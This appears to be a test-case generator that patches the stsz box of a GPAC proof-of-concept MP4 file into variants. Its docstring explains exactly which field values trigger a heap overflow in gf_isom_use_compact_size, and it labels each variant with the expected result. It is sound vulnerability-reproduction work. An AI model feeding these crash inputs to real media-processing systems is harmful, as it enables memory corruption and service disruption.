#!/usr/bin/env python3
"""Generate stsz-box variants of the gpac.cve-2023-46927 PoC.

Usage: python3 cstz_make_cases.py POC OUTDIR EXPECTED.tsv

The PoC (poc1gpac) carries one stsz box with sample_size=3, sample_count=0,
a constant-sample-size table that declares no samples.  The heap overflow in
gf_isom_use_compact_size (isom_write.c) is reached when the compact-table
branch is entered with sample_size!=0 and sample_count==0: the branch
allocates sizeof(u32)*sample_count bytes and then memset()s sizeof(u32)
bytes, so the only case where the write exceeds the allocation is count==0.

Each case rewrites the stsz sample_size and sample_count fields in place and
is labelled with the oracle result of the compact-size conversion at the
isom_write.c memset: "overflow" when the branch is entered with count==0
(memset of 4 bytes into malloc(0)), "fits" when the branch is entered with
count>=1 (malloc>=4), "skip" when sample_size==0 (branch not entered).  The
label is the expectation at the patched call; whether MP4Box rejects the file
earlier for other reasons is read from the instrumented COMPACT-ENTRY log.
"""
import struct
import sys
from pathlib import Path

# Offset of the 'stsz' tag inside poc1gpac (box starts 4 bytes earlier).
TAGPOS = 31630

CASES = [
    # name, sample_size, sample_count, oracle
    ("size3_count0", 3, 0, "overflow"),
    ("size3_count1", 3, 1, "fits"),
    ("size3_count2", 3, 2, "fits"),
    ("size3_count5", 3, 5, "fits"),
    ("size1_count0", 1, 0, "overflow"),
    ("size255_count0", 255, 0, "overflow"),
    ("size0_count0", 0, 0, "skip"),
    ("size0_count3", 0, 3, "skip"),
]


def main():
    poc, outdir, exp = sys.argv[1], Path(sys.argv[2]), sys.argv[3]
    data = bytearray(Path(poc).read_bytes())
    assert data[TAGPOS:TAGPOS + 4] == b"stsz", "stsz tag not at expected offset"
    boxstart = TAGPOS - 4
    size_off = boxstart + 12
    count_off = boxstart + 16
    outdir.mkdir(parents=True, exist_ok=True)
    rows = []
    for name, ssize, scount, oracle in CASES:
        b = bytearray(data)
        b[size_off:size_off + 4] = struct.pack(">I", ssize)
        b[count_off:count_off + 4] = struct.pack(">I", scount)
        p = outdir / f"cstz_{name}"
        p.write_bytes(b)
        rows.append(f"cstz_{name}\t{ssize}\t{scount}\t{oracle}")
    Path(exp).write_text("case\tsample_size\tsample_count\toracle\n" + "\n".join(rows) + "\n")
    print(f"wrote {len(CASES)} cases to {outdir}")


if __name__ == "__main__":
    main()
